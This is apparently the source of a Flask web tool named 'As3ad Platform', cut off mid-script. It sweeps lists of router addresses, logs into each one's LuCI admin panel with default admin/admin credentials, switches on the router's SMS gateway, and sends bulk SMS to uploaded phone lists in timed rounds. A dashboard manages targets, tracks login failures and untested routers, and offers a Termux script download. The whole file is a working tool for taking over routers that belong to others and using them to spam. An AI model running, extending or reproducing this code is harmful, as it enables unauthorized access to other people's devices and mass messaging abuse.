#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
As3ad Platform - Final Fixed Version
تنظيف قوي للنص + المنطق الأصلي + Status فوري
"""

import os
import json
import time
import random
import re
import html
import urllib.parse
import threading
from datetime import datetime
from flask import Flask, request, render_template_string, session, redirect, url_for, Response, jsonify

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass

app = Flask(__name__)
app.secret_key = "As3ad_Enterprise_Secret_2024"

# ====================== الملفات ======================
TARGETS_FILE    = "targets.txt"
PHONES_FILE     = "phones.txt"
TEXTS_FILE      = "texts.txt"
CHECKED_FILE    = "sms_checked.txt"
SUCCESS_FILE    = "sms_success.txt"
OPERATIONS_FILE = "operations.jsonl"
JOB_STATUS_FILE = "job_status.json"

# ====================== بيانات الدخول ======================
DEFAULT_SMS_USER    = "smsuser"
DEFAULT_SMS_PASS    = "123456"
DEFAULT_ROUTER_USER = "admin"
DEFAULT_ROUTER_PASS = "admin"
TIMEOUT = 15

# ====================== حالة الجوب ======================
job_lock = threading.Lock()
current_job = {
    "running": False, "stop_requested": False,
    "total": 0, "done": 0, "success": 0, "failed": 0,
    "current_target": "", "started_at": None,
    "rounds": 10, "delay_between_routers": 5, "delay_between_rounds": 10
}

# ====================== Helpers ======================
def load_json(path, default=None):
    if default is None: default = {}
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return default

def save_json(path, data):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)
        f.flush()
        try: os.fsync(f.fileno())
        except Exception: pass

def load_lines(path):
    if not os.path.exists(path): return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")
        f.flush()
        try: os.fsync(f.fileno())
        except Exception: pass

def normalize_target(target):
    if not target: return None
    target = str(target).strip()
    target = re.sub(r'^https?://', '', target, flags=re.IGNORECASE).rstrip('/').strip()
    target = target.replace(" ", "")
    if not target: return None
    if ',' in target:
        target = target.split(',')[0].strip()
    if ':' in target:
        parts = target.rsplit(':', 1)
        host = parts[0].strip()
        port = parts[1].strip()
        if not host or not port.isdigit(): return None
        port = str(int(port))
        if not (1 <= int(port) <= 65535): return None
        return f"{host}:{port}"
    else:
        if re.match(r'^[a-zA-Z0-9\.\-]+$', target):
            return f"{target}:443"
    return None

def normalize_phone(phone):
    if not phone: return None
    phone = str(phone).strip()
    phone = re.sub(r'[^\d+]', '', phone)
    if not phone: return None
    if phone.startswith("00"):
        phone = "+" + phone[2:]
    digits_only = re.sub(r'\D', '', phone)
    if len(digits_only) < 7: return None
    return phone

def clean_text(text):
    """تنظيف قوي جداً للنص قبل الإرسال"""
    if not text:
        return ""
    text = str(text).strip()

    # فك HTML entities مراراً
    for _ in range(3):
        text = html.unescape(text)

    # فك URL encoding
    text = urllib.parse.unquote(text)

    # تحويل + إلى مسافات
    text = text.replace('+', ' ')

    # إزالة أي بقايا entities
    replacements = {
        '&#039;': "'", '&apos;': "'", '&#39;': "'",
        '&quot;': '"', '&#34;': '"',
        '&amp;': '&', '&#38;': '&',
        '&lt;': '<', '&gt;': '>',
        '\xa0': ' ', '\u00a0': ' '
    }
    for old, new in replacements.items():
        text = text.replace(old, new)

    # تنظيف مسافات زائدة
    text = re.sub(r'\s+', ' ', text).strip()
    return text

def load_checked():
    s = {}
    for line in load_lines(CHECKED_FILE):
        parts = line.split("|")
        n = normalize_target(parts[0].strip())
        if n:
            s[n] = parts[1].strip() if len(parts) > 1 else "Processed"
    return s

def load_success_count():
    return len(load_lines(SUCCESS_FILE))

def append_operation(op):
    with open(OPERATIONS_FILE, "a", encoding="utf-8") as f:
        f.write(json.dumps(op, ensure_ascii=False) + "\n")
        f.flush()
        try: os.fsync(f.fileno())
        except Exception: pass

def load_operations():
    ops = []
    if os.path.exists(OPERATIONS_FILE):
        with open(OPERATIONS_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line: continue
                try: ops.append(json.loads(line))
                except Exception: pass
    return ops

# ====================== منطق الراوتر ======================
def router_login(session, host, port):
    for protocol in ("https", "http"):
        try:
            base = f"{protocol}://{host}:{port}"
            url = f"{base}/cgi-bin/luci"
            data = {
                "luci_username": DEFAULT_ROUTER_USER,
                "luci_password": DEFAULT_ROUTER_PASS
            }
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": base,
                "Referer": url,
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
            }
            r = session.post(url, data=data, headers=headers, timeout=TIMEOUT, allow_redirects=False)

            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    stok = loc.split("stok=")[1].split("/")[0].split(";")[0]
                    return protocol, stok

            if r.status_code == 200 and "stok=" in r.url:
                stok = r.url.split("stok=")[1].split("/")[0]
                return protocol, stok
        except Exception:
            continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{protocol}://{host}:{port}"
    url = f"{base}/cgi-bin/luci/;stok={stok}/admin/services/sms/smsgateway"

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base,
        "Referer": url + "/",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
    }

    try:
        session.get(url + "/", headers=headers, timeout=TIMEOUT)
    except Exception:
        pass

    try:
        files = {
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, DEFAULT_SMS_USER),
            "cbid.sms.gateway.password": (None, DEFAULT_SMS_PASS),
            "cbi.apply": (None, "Save & Apply")
        }
        r = session.post(url, files=files, headers=headers, timeout=TIMEOUT)
        if r.status_code == 200 and ("Configuration applied" in r.text or "Applying changes" in r.text or "cbi-apply" in r.text):
            return True
    except Exception:
        pass

    try:
        data = {
            "cbi.submit": "1",
            "cbi.cbe.sms.gateway.enabled": "1",
            "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": DEFAULT_SMS_USER,
            "cbid.sms.gateway.password": DEFAULT_SMS_PASS,
            "cbi.apply": "Save & Apply"
        }
        headers2 = headers.copy()
        headers2["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers2, timeout=TIMEOUT)
        if r.status_code == 200:
            return True
    except Exception:
        pass

    return False

def send_sms(session, protocol, host, port, phone, text):
    """إرسال مع تنظيف قوي"""
    text = clean_text(text)

    url = f"{protocol}://{host}:{port}/cgi-bin/sms_send"
    params = {
        "username": DEFAULT_SMS_USER,
        "password": DEFAULT_SMS_PASS,
        "number": phone,
        "text": text
    }
    try:
        r = session.get(url, params=params, timeout=TIMEOUT)
        return r.status_code == 200, (r.text or "")[:150]
    except Exception as e:
        return False, str(e)[:150]

# ====================== Job Runner ======================
def run_round_robin_job(rounds, delay_between_routers, delay_between_rounds, selected_targets=None):
    global current_job

    # تحميل وتنظيف النصوص مرة واحدة
    raw_texts = load_lines(TEXTS_FILE)
    texts_list = [clean_text(t) for t in raw_texts if clean_text(t)]
    phones_list = load_lines(PHONES_FILE)

    all_targets = load_lines(TARGETS_FILE)
    if selected_targets:
        targets = [t for t in all_targets if t in selected_targets]
    else:
        targets = all_targets

    total_messages = len(targets) * rounds

    with job_lock:
        current_job.update({
            "running": True, "stop_requested": False,
            "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "total": total_messages, "done": 0, "success": 0, "failed": 0,
            "rounds": rounds, "delay_between_routers": delay_between_routers,
            "delay_between_rounds": delay_between_rounds, "current_target": ""
        })
        save_json(JOB_STATUS_FILE, current_job)

    if not targets or not phones_list:
        with job_lock:
            current_job["running"] = False
            save_json(JOB_STATUS_FILE, current_job)
        return

    # تجهيز الجلسات + كتابة الستاتوس فوراً
    router_sessions = {}
    for t in targets:
        full = normalize_target(t)
        if not full:
            append_line(CHECKED_FILE, f"{t} | INVALID")
            continue

        host, port = full.split(":")
        sess = requests.Session()
        sess.verify = False

        proto, stok = router_login(sess, host, port)
        if not stok:
            append_line(CHECKED_FILE, f"{t} | LOGIN FAIL")
            router_sessions[t] = {"alive": False, "sent": 0, "failed": 0}
            continue

        enabled = enable_sms_gateway(sess, proto, host, port, stok)
        if not enabled:
            time.sleep(1)
            enabled = enable_sms_gateway(sess, proto, host, port, stok)

        if not enabled:
            append_line(CHECKED_FILE, f"{t} | GATEWAY FAIL")
            router_sessions[t] = {"alive": False, "sent": 0, "failed": 0}
            continue

        time.sleep(1.5)

        append_line(CHECKED_FILE, f"{t} | LOGIN OK")
        router_sessions[t] = {
            "session": sess,
            "protocol": proto,
            "stok": stok,
            "host": host,
            "port": port,
            "alive": True,
            "sent": 0,
            "failed": 0
        }

    phone_idx = 0

    try:
        for rnd in range(1, rounds + 1):
            if current_job.get("stop_requested"):
                break

            for i, t in enumerate(targets):
                if current_job.get("stop_requested"):
                    break

                rd = router_sessions.get(t)
                if not rd or not rd.get("alive"):
                    continue

                phone = phones_list[phone_idx % len(phones_list)]
                phone_idx += 1

                if texts_list:
                    text = random.choice(texts_list)
                else:
                    text = f"{i+1}-{rnd}"

                # تنظيف نهائي قبل الإرسال
                text = clean_text(text)

                with job_lock:
                    current_job["current_target"] = f"{t} (Round {rnd}/{rounds})"
                    save_json(JOB_STATUS_FILE, current_job)

                ok, err = send_sms(rd["session"], rd["protocol"], rd["host"], rd["port"], phone, text)

                if not ok:
                    proto, stok = router_login(rd["session"], rd["host"], rd["port"])
                    if stok:
                        enable_sms_gateway(rd["session"], proto, rd["host"], rd["port"], stok)
                        time.sleep(1)
                        rd["protocol"] = proto
                        rd["stok"] = stok
                        ok, err = send_sms(rd["session"], rd["protocol"], rd["host"], rd["port"], phone, text)

                    if not ok:
                        rd["alive"] = False

                if ok:
                    rd["sent"] += 1
                else:
                    rd["failed"] += 1

                op = {
                    "ts": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    "target": t,
                    "seq": i + 1,
                    "round": rnd,
                    "phone": phone,
                    "text": text,          # النص النظيف
                    "ok": bool(ok),
                    "err": err
                }
                append_operation(op)

                with job_lock:
                    current_job["done"] += 1
                    if ok:
                        current_job["success"] += 1
                    else:
                        current_job["failed"] += 1
                    save_json(JOB_STATUS_FILE, current_job)

                if i < len(targets) - 1:
                    time.sleep(delay_between_routers)

            if rnd < rounds and not current_job.get("stop_requested"):
                with job_lock:
                    current_job["current_target"] = f"Round {rnd} finished. Waiting {delay_between_rounds}s..."
                    save_json(JOB_STATUS_FILE, current_job)
                time.sleep(delay_between_rounds)

    finally:
        for t, rd in router_sessions.items():
            if rd.get("alive") and rd.get("sent", 0) > 0:
                status = f"SENT {rd['sent']}/{rounds}"
                append_line(CHECKED_FILE, f"{t} | {status}")
                append_line(SUCCESS_FILE, f"{t} | {status}")
            elif not rd.get("alive"):
                pass
            else:
                append_line(CHECKED_FILE, f"{t} | FAILED")

        with job_lock:
            current_job["running"] = False
            current_job["current_target"] = ""
            save_json(JOB_STATUS_FILE, current_job)

# ====================== الواجهة (نفس السابقة) ======================
LOGIN_HTML = """
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad Admin | Login</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
<style>
:root{--bg:#f8fafc;--card:#ffffff;--primary:#2563eb;--primary-hover:#1d4ed8;--text:#1e293b;--muted:#64748b;--border:#e2e8f0;--danger:#ef4444}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Inter',sans-serif}
body{background:var(--bg);color:var(--text);display:flex;justify-content:center;align-items:center;height:100vh}
.box{background:var(--card);padding:40px;border-radius:12px;box-shadow:0 4px 6px -1px rgba(0,0,0,0.1);width:100%;max-width:400px;border:1px solid var(--border)}
.logo{font-size:24px;font-weight:700;color:var(--primary);margin-bottom:8px;text-align:center}
.sub{color:var(--muted);margin-bottom:28px;font-size:14px;text-align:center}
.ig{margin-bottom:20px;text-align:left}
label{display:block;margin-bottom:6px;font-size:13px;font-weight:600;color:var(--text)}
input{width:100%;padding:10px 14px;background:#fff;border:1px solid var(--border);border-radius:8px;color:var(--text);outline:none;font-size:14px;transition:border .2s}
input:focus{border-color:var(--primary);box-shadow:0 0 0 3px rgba(37,99,235,0.1)}
button{width:100%;padding:12px;background:var(--primary);color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:600;cursor:pointer;transition:background .2s}
button:hover{background:var(--primary-hover)}
.err{color:var(--danger);background:#fef2f2;padding:10px;border-radius:8px;margin-bottom:16px;font-size:13px;border:1px solid #fecaca;text-align:center}
</style>
</head>
<body>
<div class="box">
<div class="logo">As3ad Admin</div>
<div class="sub">Sign in to manage your routers</div>
{% if error %}<div class="err">{{ error }}</div>{% endif %}
<form method="POST">
<div class="ig"><label>Username</label><input type="text" name="username" required autocomplete="off"></div>
<div class="ig"><label>Password</label><input type="password" name="password" required></div>
<button type="submit">Sign In</button>
</form>
</div>
</body>
</html>
"""

DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad Admin | Dashboard</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
<style>
:root{--bg:#f8fafc;--card:#ffffff;--primary:#2563eb;--primary-hover:#1d4ed8;--text:#1e293b;--muted:#64748b;--border:#e2e8f0;--success:#10b981;--danger:#ef4444;--warning:#f59e0b}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Inter',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--card);border-bottom:1px solid var(--border);padding:0 24px;height:64px;display:flex;justify-content:space-between;align-items:center;position:sticky;top:0;z-index:100}
.brand{font-size:18px;font-weight:700;color:var(--primary)}
.nav-links{display:flex;gap:24px;align-items:center}
.nav-links a{text-decoration:none;font-weight:500;font-size:14px;color:var(--muted);transition:color .2s}
.nav-links a:hover{color:var(--primary)}
.nav-links a.active{color:var(--primary);font-weight:600}
.wrap{max-width:1100px;margin:0 auto;padding:32px 24px}
h1{font-size:24px;font-weight:700;margin-bottom:24px;color:var(--text)}
.card{background:var(--card);border:1px solid var(--border);border-radius:12px;padding:24px;margin-bottom:24px;box-shadow:0 1px 3px rgba(0,0,0,0.05)}
.card-title{font-size:16px;font-weight:600;margin-bottom:20px;color:var(--text)}
.fg{margin-bottom:16px}
label{display:block;margin-bottom:6px;font-size:13px;font-weight:600;color:var(--text)}
input,select,textarea{width:100%;padding:10px 14px;background:#fff;border:1px solid var(--border);border-radius:8px;color:var(--text);outline:none;font-size:14px;transition:border .2s}
input:focus,select:focus,textarea:focus{border-color:var(--primary);box-shadow:0 0 0 3px rgba(37,99,235,0.1)}
textarea{resize:vertical;min-height:100px;font-family:monospace}
.row{display:grid;grid-template-columns:1fr 1fr;gap:16px}
.btn{padding:10px 16px;border:none;border-radius:8px;font-weight:600;font-size:14px;cursor:pointer;transition:all .2s;display:inline-flex;align-items:center;gap:6px}
.btn-p{background:var(--primary);color:#fff}
.btn-p:hover{background:var(--primary-hover)}
.btn-d{background:var(--danger);color:#fff}
.btn-w{background:var(--warning);color:#fff}
.btn-outline{background:#fff;border:1px solid var(--border);color:var(--text)}
.btn-outline:hover{background:var(--bg)}
.btn-sm{padding:6px 12px;font-size:12px}
.btn:disabled{opacity:.6;cursor:not-allowed}
.btns{display:flex;flex-wrap:wrap;gap:12px;margin-top:16px}
.stat{display:grid;grid-template-columns:repeat(4,1fr);gap:16px;margin-bottom:24px}
.stat-box{background:var(--card);border:1px solid var(--border);border-radius:12px;padding:20px;box-shadow:0 1px 3px rgba(0,0,0,0.05)}
.stat-box .n{font-size:28px;font-weight:700;color:var(--text)}
.stat-box .l{font-size:13px;color:var(--muted);margin-top:4px;font-weight:500}
.stat-box.ok .n{color:var(--success)}
.stat-box.fail .n{color:var(--danger)}
.info{background:#eff6ff;border:1px solid #bfdbfe;color:#1e40af;border-radius:8px;padding:16px;font-size:14px;margin-bottom:24px;line-height:1.5}
.progress-bar{height:8px;background:var(--border);border-radius:4px;overflow:hidden;margin-bottom:16px}
.progress-bar div{height:100%;background:var(--primary);transition:width .3s ease}
.targets-list{max-height:400px;overflow-y:auto;border:1px solid var(--border);border-radius:8px;margin-top:12px;background:#f8fafc}
.target-item{display:flex;align-items:center;gap:12px;padding:12px 16px;border-bottom:1px solid var(--border);font-size:14px;cursor:pointer;transition:background .2s}
.target-item:last-child{border-bottom:none}
.target-item:hover{background:#fff}
.target-item input[type=checkbox]{width:18px;height:18px;margin:0;cursor:pointer;accent-color:var(--primary)}
.target-item .seq{color:var(--muted);font-weight:600;min-width:30px}
.target-item .address{font-family:monospace;font-size:13px;font-weight:500;flex:1}
.target-item .status-badge{font-size:11px;padding:4px 8px;border-radius:12px;font-weight:600}
.sb-ok{background:#d1fae5;color:#065f46}
.sb-fail{background:#fee2e2;color:#991b1b}
.sb-warn{background:#fef3c7;color:#92400e}
.sb-none{background:#f1f5f9;color:#475569}
.targets-toolbar{display:flex;gap:12px;align-items:center;flex-wrap:wrap;margin-top:16px;font-size:13px;color:var(--muted)}
.targets-toolbar .count{color:var(--primary);font-weight:600}
.batch-hint{background:#fffbeb;border:1px solid #fde68a;border-radius:8px;padding:16px;font-size:13px;line-height:1.6;color:#92400e;margin-top:16px}
@media(max-width:768px){.row,.stat{grid-template-columns:1fr}.top{padding:0 16px}.wrap{padding:20px 16px}}
</style>
</head>
<body>
<div class="top">
  <div class="brand">As3ad Admin</div>
  <div class="nav-links">
    <a href="/" class="active">Dashboard</a>
    <a href="/logs">Operations Log</a>
    <a href="/logout" style="color:var(--danger)">Logout</a>
  </div>
</div>

<div class="wrap">
  <h1>Dashboard</h1>

  <div class="stat">
    <div class="stat-box"><div class="n" id="sTotal">0</div><div class="l">Total Messages</div></div>
    <div class="stat-box"><div class="n" id="sDone">0</div><div class="l">Processed</div></div>
    <div class="stat-box ok"><div class="n" id="sSuccess">0</div><div class="l">Success</div></div>
    <div class="stat-box fail"><div class="n" id="sFailed">0</div><div class="l">Failed</div></div>
  </div>
  
  <div class="progress-bar"><div id="prog" style="width:0%"></div></div>
  <div class="info" id="statusLine">Status: Idle</div>

  <div class="card">
    <div class="card-title">1) Target Routers</div>
    <div class="fg">
      <label>Upload .txt file (one ip:port per line)</label>
      <input type="file" id="targetsFile" accept=".txt">
    </div>
    <div class="fg">
      <label>Or paste addresses here</label>
      <textarea id="targetsPaste" placeholder="192.168.1.1:443&#10;10.0.0.5:8443" style="min-height:80px"></textarea>
    </div>
    <button class="btn btn-outline" onclick="saveTargets()">Save Targets</button>
    <span id="targetsInfo" style="margin-left:12px;font-size:13px;color:var(--muted)"></span>

    <div class="targets-toolbar" id="targetsToolbar" style="display:none">
      <button class="btn btn-outline btn-sm" onclick="selectAll(true)">Select All</button>
      <button class="btn btn-outline btn-sm" onclick="selectAll(false)">Deselect All</button>
      <button class="btn btn-outline btn-sm" onclick="selectOnlyUnchecked()">Only Untested</button>
      <button class="btn btn-outline btn-sm" onclick="exportSelected()">Export Selected</button>
      <span style="margin-left:auto">Selected: <span class="count" id="selectedCount">0</span> / <span id="totalCount">0</span></span>
    </div>
    <div class="targets-list" id="targetsList" style="display:none"></div>
  </div>

  <div class="card">
    <div class="card-title">2) Recipient Phone Numbers</div>
    <div class="fg">
      <label>Upload .txt file (one number per line)</label>
      <input type="file" id="phonesFile" accept=".txt" onchange="loadPhonesFromFile(this)">
    </div>
    <div class="fg">
      <label>Or paste numbers here (one per line)</label>
      <textarea id="phonesInput" placeholder="+972500000001&#10;+972500000002" style="min-height:80px"></textarea>
    </div>
    <button class="btn btn-outline" onclick="savePhones()">Save Phones</button>
    <span id="phonesInfo" style="margin-left:12px;font-size:13px;color:var(--muted)"></span>
    <div style="font-size:13px;color:var(--muted);margin-top:12px">Currently: <b id="phonesCount" style="color:var(--primary)">0</b> phone number(s)</div>
  </div>

  <div class="card">
    <div class="card-title">3) Message Text File (Optional)</div>
    <div class="fg">
      <label>Upload .txt file (one text per line)</label>
      <input type="file" id="textsFile" accept=".txt" onchange="loadTextsFromFile(this)">
    </div>
    <div class="fg" id="textsPreviewBox" style="display:none">
      <label>Preview — <span id="textsCount">0</span> text(s) loaded</label>
      <textarea id="textsInput" style="min-height:100px"></textarea>
    </div>
    <div style="display:flex;gap:12px;flex-wrap:wrap;margin-top:12px">
      <button class="btn btn-outline" onclick="saveTexts()">Save Texts</button>
      <button class="btn btn-outline" onclick="clearTexts()">Clear Texts</button>
      <span id="textsInfo" style="font-size:13px;color:var(--muted);align-self:center"></span>
    </div>
  </div>

  <div class="card">
    <div class="card-title">4) Sequential Round-Robin Settings</div>
    <div class="row">
      <div class="fg">
        <label>Number of Rounds (Messages per router)</label>
        <input type="number" id="rounds" value="10" min="1" max="1000">
      </div>
      <div class="fg">
        <label>Delay between routers (seconds)</label>
        <input type="number" id="delayBetweenRouters" value="5" min="1" max="60">
      </div>
    </div>
    <div class="row">
      <div class="fg">
        <label>Delay between rounds (seconds)</label>
        <input type="number" id="delayBetweenRounds" value="10" min="1" max="300">
      </div>
    </div>
    <div class="batch-hint">
      <b>How it works:</b> Router 1 sends 1 SMS → Router 2 sends 1 SMS... After all routers finish one round they wait the "Delay between rounds".
    </div>
  </div>

  <div class="card">
    <div class="card-title">5) Job Controls</div>
    <div class="btns">
      <button class="btn btn-p" id="btnStart" onclick="startJob()">▶ Start / Resume</button>
      <button class="btn btn-d" id="btnStop" onclick="stopJob()" disabled>⏹ Stop</button>
      <button class="btn btn-w" onclick="resetProgress()">↺ Reset Progress</button>
      <button class="btn btn-outline" onclick="downloadTermux()">⬇ Download Termux Script</button>
      <button class="btn btn-outline" onclick="downloadSuccess()">⬇ Download Results</button>
      <button class="btn btn-outline" onclick="window.location.href='/logs'">View Logs</button>
    </div>
  </div>
</div>

<script>
let allTargets = [];
let checkedTargets = new Map();

async function saveTargets(){
  try {
    const file = document.getElementById('targetsFile').files[0];
    const paste = document.getElementById('targetsPaste').value;
    const fd = new FormData();
    if(file) fd.append('file', file);
    fd.append('paste', paste);
    const r = await fetch('/api/save-targets', {method:'POST', body:fd, cache: 'no-store'});
    const d = await r.json();
    if (!r.ok) throw new Error(d.error || 'Server error');
    document.getElementById('targetsInfo').innerText = d.message || '';
    await loadTargetsList();
    refreshStatus();
  } catch (err) {
    alert('Error saving targets: ' + err.message);
  }
}

async function loadTargetsList(){
  try {
    const r = await fetch('/api/targets', {cache: 'no-store'});
    const d = await r.json();
    allTargets = d.targets || [];
    checkedTargets = new Map(Object.entries(d.checked || {}));
    renderTargetsList();
  } catch (err) { console.error(err); }
}

function getStatusBadge(status) {
  if(!status) return `<span class="status-badge sb-none">Untested</span>`;
  if(status.includes('SENT') || status.includes('LOGIN OK')) return `<span class="status-badge sb-ok">${status}</span>`;
  if(status.includes('LOGIN FAIL') || status.includes('GATEWAY FAIL') || status.includes('FAIL') || status.includes('INVALID')) 
    return `<span class="status-badge sb-fail">${status}</span>`;
  return `<span class="status-badge sb-warn">${status}</span>`;
}

function renderTargetsList(){
  const listEl = document.getElementById('targetsList');
  const toolbar = document.getElementById('targetsToolbar');
  if(!allTargets.length){
    listEl.style.display = 'none';
    toolbar.style.display = 'none';
    return;
  }
  listEl.style.display = 'block';
  toolbar.style.display = 'flex';
  listEl.innerHTML = allTargets.map((t, i) => {
    const status = checkedTargets.get(t);
    const isChecked = !status; 
    return `<label class="target-item">
      <input type="checkbox" class="target-cb" data-target="${t}" ${isChecked ? 'checked' : ''} onchange="updateSelectedCount()">
      <span class="seq">${i+1}.</span>
      <span class="address">${t}</span>
      ${getStatusBadge(status)}
    </label>`;
  }).join('');
  document.getElementById('totalCount').innerText = allTargets.length;
  updateSelectedCount();
}

function updateSelectedCount(){
  const n = document.querySelectorAll('.target-cb:checked').length;
  document.getElementById('selectedCount').innerText = n;
}

function selectAll(val){
  document.querySelectorAll('.target-cb').forEach(cb => cb.checked = val);
  updateSelectedCount();
}

function selectOnlyUnchecked(){
  document.querySelectorAll('.target-cb').forEach(cb => {
    const t = cb.getAttribute('data-target');
    cb.checked = !checkedTargets.has(t);
  });
  updateSelectedCount();
}

function exportSelected(){
  const selected = Array.from(document.querySelectorAll('.target-cb:checked')).map(cb => cb.getAttribute('data-target'));
  if(!selected.length){ alert('No targets selected'); return; }
  const blob = new Blob([selected.join('\\n') + '\\n'], {type: 'text/plain;charset=utf-8'});
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = 'selected_targets_' + new Date().toISOString().slice(0,10) + '.txt';
  a.click();
}

function loadPhonesFromFile(input){
  const f = input.files[0]; if(!f) return;
  const reader = new FileReader();
  reader.onload = (e) => { document.getElementById('phonesInput').value = e.target.result; updatePhonesCount(); };
  reader.readAsText(f);
}

function updatePhonesCount(){
  const n = document.getElementById('phonesInput').value.split('\\n').map(s => s.trim()).filter(Boolean).length;
  document.getElementById('phonesCount').innerText = n;
}

async function loadPhones(){
  try {
    const r = await fetch('/api/phones', {cache: 'no-store'}); const d = await r.json();
    document.getElementById('phonesInput').value = (d.phones || []).join('\\n');
    updatePhonesCount();
  } catch (err) { console.error(err); }
}

async function savePhones(){
  try {
    const phones = document.getElementById('phonesInput').value.split('\\n').map(s => s.trim()).filter(Boolean);
    const r = await fetch('/api/save-phones', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({phones}), cache: 'no-store'});
    const d = await r.json();
    if (!r.ok) throw new Error(d.error || 'Server error');
    document.getElementById('phonesInfo').innerText = d.message || '';
    updatePhonesCount();
  } catch (err) {
    alert('Error saving phones: ' + err.message);
  }
}

document.getElementById('phonesInput').addEventListener('input', updatePhonesCount);

function loadTextsFromFile(input){
  const f = input.files[0]; if(!f) return;
  const reader = new FileReader();
  reader.onload = (e) => {
    document.getElementById('textsInput').value = e.target.result;
    document.getElementById('textsPreviewBox').style.display = 'block';
    updateTextsCount();
  };
  reader.readAsText(f);
}

function updateTextsCount(){
  const n = document.getElementById('textsInput').value.split('\\n').map(s => s.trim()).filter(Boolean).length;
  document.getElementById('textsCount').innerText = n;
}

document.getElementById('textsInput')?.addEventListener('input', updateTextsCount);

async function loadTexts(){
  try {
    const r = await fetch('/api/texts', {cache: 'no-store'}); const d = await r.json();
    const texts = d.texts || [];
    if(texts.length){
      document.getElementById('textsInput').value = texts.join('\\n');
      document.getElementById('textsPreviewBox').style.display = 'block';
    }
    document.getElementById('textsCount').innerText = texts.length;
  } catch (err) { console.error(err); }
}

async function saveTexts(){
  try {
    const texts = document.getElementById('textsInput').value.split('\\n').map(s => s.trim()).filter(Boolean);
    const r = await fetch('/api/save-texts', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({texts}), cache: 'no-store'});
    const d = await r.json();
    if (!r.ok) throw new Error(d.error || 'Server error');
    document.getElementById('textsInfo').innerText = d.message || '';
  } catch (err) {
    alert('Error saving texts: ' + err.message);
  }
}

async function clearTexts(){
  if(!confirm('Clear all saved texts?')) return;
  try {
    await fetch('/api/clear-texts', {method:'POST'});
    document.getElementById('textsInput').value = '';
    document.getElementById('textsPreviewBox').style.display = 'none';
    document.getElementById('textsInfo').innerText = 'Texts cleared';
  } catch (err) { alert(err.message); }
}

async function startJob(){
  const phones = document.getElementById('phonesInput').value.split('\\n').map(s => s.trim()).filter(Boolean);
  if(!phones.length){ alert('Add at least one phone number'); return; }
  const selected = Array.from(document.querySelectorAll('.target-cb:checked')).map(cb => cb.getAttribute('data-target'));
  if(!selected.length){ alert('Select at least one target'); return; }

  const body = {
    phones,
    rounds: parseInt(document.getElementById('rounds').value)||1,
    delay_between_routers: parseInt(document.getElementById('delayBetweenRouters').value)||5,
    delay_between_rounds: parseInt(document.getElementById('delayBetweenRounds').value)||10,
    selected_targets: selected
  };
  
  try {
    const r = await fetch('/api/start', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(body)});
    const d = await r.json();
    if(!r.ok) throw new Error(d.error || 'Error starting job');
    document.getElementById('btnStart').disabled = true;
    document.getElementById('btnStop').disabled = false;
    pollStatus();
  } catch (err) {
    alert(err.message);
  }
}

async function stopJob(){
  await fetch('/api/stop', {method:'POST'});
  document.getElementById('btnStart').disabled = false;
  document.getElementById('btnStop').disabled = true;
}

async function resetProgress(){
  if(!confirm('Reset all progress?')) return;
  await fetch('/api/reset', {method:'POST'});
  await loadTargetsList();
  refreshStatus();
}

function downloadTermux(){ window.location.href = '/api/termux-script'; }
function downloadSuccess(){ window.location.href = '/api/download-success'; }

async function refreshStatus(){
  try {
    const r = await fetch('/api/status', {cache: 'no-store'}); const d = await r.json();
    document.getElementById('sTotal').innerText = d.total || 0;
    document.getElementById('sDone').innerText = d.done || 0;
    document.getElementById('sSuccess').innerText = d.success || 0;
    document.getElementById('sFailed').innerText = d.failed || 0;
    document.getElementById('prog').style.width = (d.total ? Math.round((d.done / d.total)*100) : 0) + '%';
    
    let line = d.running ? '🟡 Running' : '⚪ Idle';
    if(d.current_target) line += ' | ' + d.current_target;
    if(d.started_at) line += ' | Started: ' + d.started_at;
    document.getElementById('statusLine').innerText = line;
    
    document.getElementById('btnStart').disabled = !!d.running;
    document.getElementById('btnStop').disabled = !d.running;
  } catch (err) { console.error(err); }
}

let pollTimer = null;
function pollStatus(){
  refreshStatus();
